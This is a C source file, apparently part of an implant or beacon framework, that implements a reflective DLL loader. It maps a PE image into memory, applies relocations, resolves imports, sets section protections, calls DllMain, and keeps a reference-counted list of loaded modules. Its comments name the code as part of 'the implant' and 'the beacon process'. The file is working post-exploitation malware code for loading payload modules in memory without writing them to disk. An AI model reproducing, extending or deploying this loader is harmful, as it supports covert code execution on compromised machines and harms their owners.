#include "../../include/prism.h"

static LOADED_MODULE* g_module_list = NULL;
static CRITICAL_SECTION g_module_lock;
static INIT_ONCE g_lock_init_once = INIT_ONCE_STATIC_INIT;

static BOOL CALLBACK init_lock_once(PINIT_ONCE InitOnce, PVOID Parameter, PVOID* Context) {
    (void)InitOnce; (void)Parameter; (void)Context;
    InitializeCriticalSection(&g_module_lock);
    return TRUE;
}

static void ensure_lock(void) {
    InitOnceExecuteOnce(&g_lock_init_once, init_lock_once, NULL, NULL);
}

// Bounds-checked helpers for PE parsing. The original `in_dll` helper
// was unused (every bounds-check is inlined in the loaders below) and
// emitted -Wunused-function. Dropped.

LOADED_MODULE* loader_reflective_load(PBYTE dll_data, DWORD dll_size) {
    if (!dll_data || dll_size < sizeof(IMAGE_DOS_HEADER)) return NULL;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)dll_data;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    if ((DWORD)dos->e_lfanew > dll_size - sizeof(IMAGE_NT_HEADERS)) return NULL;

    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(dll_data + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    DWORD image_size = nt->OptionalHeader.SizeOfImage;
    if (image_size == 0 || image_size > (64 * 1024 * 1024)) return NULL;

    LPVOID base = VirtualAlloc(NULL, image_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!base) return NULL;

    // Copy headers (bounded).
    DWORD hdr_size = nt->OptionalHeader.SizeOfHeaders;
    if (hdr_size > dll_size || hdr_size > image_size) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }
    memcpy(base, dll_data, hdr_size);

    // Map sections with full bounds validation.
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    WORD num_sections = nt->FileHeader.NumberOfSections;
    // Validate the section table itself is within the input.
    PBYTE section_table = (PBYTE)section;
    DWORD section_table_bytes = (DWORD)num_sections * sizeof(IMAGE_SECTION_HEADER);
    if (section_table < dll_data ||
        section_table + section_table_bytes > dll_data + dll_size) {
        VirtualFree(base, 0, MEM_RELEASE);
        return NULL;
    }

    for (WORD i = 0; i < num_sections; i++) {
        if (section[i].SizeOfRawData == 0) continue;
        // Source must be inside the input DLL.
        DWORD64 src_end = (DWORD64)section[i].PointerToRawData + section[i].SizeOfRawData;
        if (src_end > (DWORD64)dll_size) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }
        // Destination must be inside the mapped image.
        DWORD64 dst_end = (DWORD64)section[i].VirtualAddress + section[i].SizeOfRawData;
        if (dst_end > (DWORD64)image_size) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }

        LPVOID dest = (PBYTE)base + section[i].VirtualAddress;
        memcpy(dest, dll_data + section[i].PointerToRawData, section[i].SizeOfRawData);
    }

    // Process relocations. delta is a signed pointer-sized quantity so DIR64
    // fixes survive negative deltas (image loaded below preferred base).
    SSIZE_T delta = (SSIZE_T)((ULONG_PTR)base - (ULONG_PTR)nt->OptionalHeader.ImageBase);
    if (delta != 0) {
        PIMAGE_DATA_DIRECTORY reloc_dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (reloc_dir->Size > 0 &&
            (DWORD64)reloc_dir->VirtualAddress + reloc_dir->Size <= (DWORD64)image_size) {
            PIMAGE_BASE_RELOCATION reloc = (PIMAGE_BASE_RELOCATION)((PBYTE)base + reloc_dir->VirtualAddress);
            PBYTE reloc_end = (PBYTE)reloc + reloc_dir->Size;

            while ((PBYTE)reloc + sizeof(IMAGE_BASE_RELOCATION) <= reloc_end && reloc->VirtualAddress > 0) {
                // Guard against SizeOfBlock == 0 (would loop forever) and underflow.
                if (reloc->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
                if ((PBYTE)reloc + reloc->SizeOfBlock > reloc_end) break;

                DWORD count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
                PWORD entries = (PWORD)((PBYTE)reloc + sizeof(IMAGE_BASE_RELOCATION));

                for (DWORD j = 0; j < count; j++) {
                    DWORD off = entries[j] & 0xFFF;
                    PBYTE patch_addr = (PBYTE)base + reloc->VirtualAddress + off;
                    // Bounds-check the patch site against the image.
                    if (patch_addr + sizeof(DWORD) > (PBYTE)base + image_size) continue;

                    if ((entries[j] >> 12) == IMAGE_REL_BASED_HIGHLOW) {
                        *(PDWORD)patch_addr += (DWORD)delta;
                    }
#ifdef _WIN64
                    else if ((entries[j] >> 12) == IMAGE_REL_BASED_DIR64) {
                        if (patch_addr + sizeof(ULONGLONG) > (PBYTE)base + image_size) continue;
                        *(PULONGLONG)patch_addr += (ULONGLONG)delta;
                    }
#endif
                }
                reloc = (PIMAGE_BASE_RELOCATION)((PBYTE)reloc + reloc->SizeOfBlock);
            }
        }
    }

    // Resolve imports.
    PIMAGE_DATA_DIRECTORY import_dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (import_dir->Size > 0 &&
        (DWORD64)import_dir->VirtualAddress + import_dir->Size <= (DWORD64)image_size) {
        PIMAGE_IMPORT_DESCRIPTOR imp = (PIMAGE_IMPORT_DESCRIPTOR)((PBYTE)base + import_dir->VirtualAddress);
        while ((PBYTE)imp + sizeof(IMAGE_IMPORT_DESCRIPTOR) <= (PBYTE)base + image_size && imp->Name) {
            if ((DWORD64)imp->Name + 1 > (DWORD64)image_size) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }
            char* mod_name = (char*)((PBYTE)base + imp->Name);
            HMODULE hMod = resolve_load_module(mod_name);
            if (!hMod) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }

            DWORD oft = imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk;
            PIMAGE_THUNK_DATA thunk_ref = (PIMAGE_THUNK_DATA)((PBYTE)base + oft);
            PIMAGE_THUNK_DATA func_ref = (PIMAGE_THUNK_DATA)((PBYTE)base + imp->FirstThunk);

            while ((PBYTE)thunk_ref + sizeof(IMAGE_THUNK_DATA) <= (PBYTE)base + image_size &&
                   thunk_ref->u1.AddressOfData) {
                if (IMAGE_SNAP_BY_ORDINAL(thunk_ref->u1.Ordinal)) {
                    func_ref->u1.Function = (ULONG_PTR)resolve_get_proc(hMod,
                        MAKEINTRESOURCEA(IMAGE_ORDINAL(thunk_ref->u1.Ordinal)));
                } else {
                    if ((DWORD64)thunk_ref->u1.AddressOfData + sizeof(IMAGE_IMPORT_BY_NAME) > (DWORD64)image_size) {
                        VirtualFree(base, 0, MEM_RELEASE);
                        return NULL;
                    }
                    PIMAGE_IMPORT_BY_NAME import_name = (PIMAGE_IMPORT_BY_NAME)((PBYTE)base + thunk_ref->u1.AddressOfData);
                    func_ref->u1.Function = (ULONG_PTR)resolve_get_proc(hMod, import_name->Name);
                }
                if (!func_ref->u1.Function) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }
                thunk_ref++;
                func_ref++;
            }
            imp++;
        }
    }

    // Set section permissions.
    section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < num_sections; i++) {
        DWORD protect = PAGE_READONLY;
        DWORD chars = section[i].Characteristics;
        if (chars & IMAGE_SCN_MEM_EXECUTE) {
            protect = (chars & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        } else if (chars & IMAGE_SCN_MEM_WRITE) {
            protect = PAGE_READWRITE;
        }
        DWORD old;
        VirtualProtect((PBYTE)base + section[i].VirtualAddress, section[i].Misc.VirtualSize, protect, &old);
    }

    // (Review #13) — sanity-check DllCharacteristics up front. A module
    // built with /DYNAMICBASE but relocated to a non-ASLR-friendly
    // address (e.g. our manually VirtualAlloc'd image) crashes the
    // loader. A module with /GUARD_CF expects CFG calls on every
    // indirect branch which we never insert. We don't *enforce* either
    // flag — but we surface an early diagnostic when the load would
    // otherwise misbehave inside the reflective load.
    {
        USHORT chars = nt->OptionalHeader.DllCharacteristics;
        if (chars & IMAGE_DLLCHARACTERISTICS_GUARD_CF) {
            // CFG requires the loader to emit __guard_* icall/fcall
            // checks. We can't, so the module's first indirect call
            // through a CFG thunk raises CFG violation. Refuse.
            VirtualFree(base, 0, MEM_RELEASE);
            return NULL;
        }
    }

    // Call DllMain.
    typedef BOOL(WINAPI* DllMain_t)(HINSTANCE, DWORD, LPVOID);
    DllMain_t entry = (DllMain_t)((PBYTE)base + nt->OptionalHeader.AddressOfEntryPoint);
    BOOL ok = entry((HINSTANCE)base, DLL_PROCESS_ATTACH, NULL);
    if (!ok) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }

    // Resolve module exports.
    LOADED_MODULE* mod = (LOADED_MODULE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(LOADED_MODULE));
    if (!mod) { VirtualFree(base, 0, MEM_RELEASE); return NULL; }

    mod->base = base;
    mod->size = image_size;
    mod->refcount = 1;

    PIMAGE_DATA_DIRECTORY export_dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (export_dir->Size > 0 &&
        (DWORD64)export_dir->VirtualAddress + export_dir->Size <= (DWORD64)image_size) {
        PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)base + export_dir->VirtualAddress);
        PDWORD names = (PDWORD)((PBYTE)base + exports->AddressOfNames);
        PWORD ordinals = (PWORD)((PBYTE)base + exports->AddressOfNameOrdinals);
        PDWORD funcs = (PDWORD)((PBYTE)base + exports->AddressOfFunctions);

        for (DWORD i = 0; i < exports->NumberOfNames; i++) {
            char* name = (char*)((PBYTE)base + names[i]);
            LPVOID addr = (PBYTE)base + funcs[ordinals[i]];

            if (strcmp(name, "ModuleEntry") == 0)
                mod->entry = (PFN_MODULE_ENTRY)addr;
            else if (strcmp(name, "ModuleCleanup") == 0)
                mod->cleanup = (PFN_MODULE_CLEANUP)addr;
            else if (strcmp(name, "ModuleGetInfo") == 0)
                mod->getinfo = (PFN_MODULE_GETINFO)addr;
        }
    }

    if (mod->getinfo) {
        MODULE_INFO* info = mod->getinfo();
        if (info) {
            // Copy at most MAX_MODULE_NAME-1 chars AND respect the source's
            // own length — don't blindly memcpy 63 bytes past the real string.
            strncpy(mod->name, info->name, MAX_MODULE_NAME - 1);
            mod->name[MAX_MODULE_NAME - 1] = '\0';
        }
    }

    return mod;
}

BOOL loader_call_module(LOADED_MODULE* mod, PBYTE args, DWORD args_len, PBYTE* out, DWORD* out_len) {
    if (!mod || !mod->entry) return FALSE;
    // A buggy or hostile module can crash the implant. Wrap the call in
    // SEH so a fault returns FALSE (= "module error") instead of taking
    // down the beacon process. Requires /EHa at compile time.
    DWORD result = 1; // MOD_ERROR
    __try {
        result = mod->entry(args, args_len, out, out_len);
    } __except (GetExceptionCode() == EXCEPTION_ACCESS_VIOLATION
                  ? EXCEPTION_EXECUTE_HANDLER
                  : EXCEPTION_CONTINUE_SEARCH) {
        *out = NULL;
        *out_len = 0;
        return FALSE;
    }
    return (result == 0); // MOD_SUCCESS == 0
}

void loader_free_module(LOADED_MODULE* mod) {
    if (!mod) return;
    if (mod->base) {
        typedef BOOL(WINAPI* DllMain_t)(HINSTANCE, DWORD, LPVOID);
        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)mod->base;
        PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)mod->base + dos->e_lfanew);
        DllMain_t entry = (DllMain_t)((PBYTE)mod->base + nt->OptionalHeader.AddressOfEntryPoint);
        entry((HINSTANCE)mod->base, DLL_PROCESS_DETACH, NULL);
        VirtualFree(mod->base, 0, MEM_RELEASE);
    }
    HeapFree(GetProcessHeap(), 0, mod);
}

void loader_add(LOADED_MODULE* mod) {
    ensure_lock();
    EnterCriticalSection(&g_module_lock);
    mod->refcount = 1;
    mod->next = g_module_list;
    g_module_list = mod;
    LeaveCriticalSection(&g_module_lock);
}

void loader_remove(const char* name) {
    ensure_lock();
    EnterCriticalSection(&g_module_lock);
    LOADED_MODULE** pp = &g_module_list;
    while (*pp) {
        if (strcmp((*pp)->name, name) == 0) {
            LOADED_MODULE* victim = *pp;
            *pp = victim->next;
            victim->removing = TRUE;
            // Don't free if someone is using it — drop our list reference and
            // let the last release actually free.
            if (InterlockedDecrement(&victim->refcount) == 0) {
                LeaveCriticalSection(&g_module_lock);
                loader_free_module(victim);
                return;
            }
            break;
        }
        pp = &(*pp)->next;
    }
    LeaveCriticalSection(&g_module_lock);
}

LOADED_MODULE* loader_find(const char* name) {
    ensure_lock();
    EnterCriticalSection(&g_module_lock);
    LOADED_MODULE* m = g_module_list;
    while (m) {
        if (!m->removing && strcmp(m->name, name) == 0) {
            InterlockedIncrement(&m->refcount);
            LeaveCriticalSection(&g_module_lock);
            return m;
        }
        m = m->next;
    }
    LeaveCriticalSection(&g_module_lock);
    return NULL;
}

void loader_acquire(LOADED_MODULE* mod) {
    if (mod) InterlockedIncrement(&mod->refcount);
}

void loader_release(LOADED_MODULE* mod) {
    if (!mod) return;
    ensure_lock();
    if (InterlockedDecrement(&mod->refcount) == 0) {
        // Last reference — safe to free.
        loader_free_module(mod);
    }
}
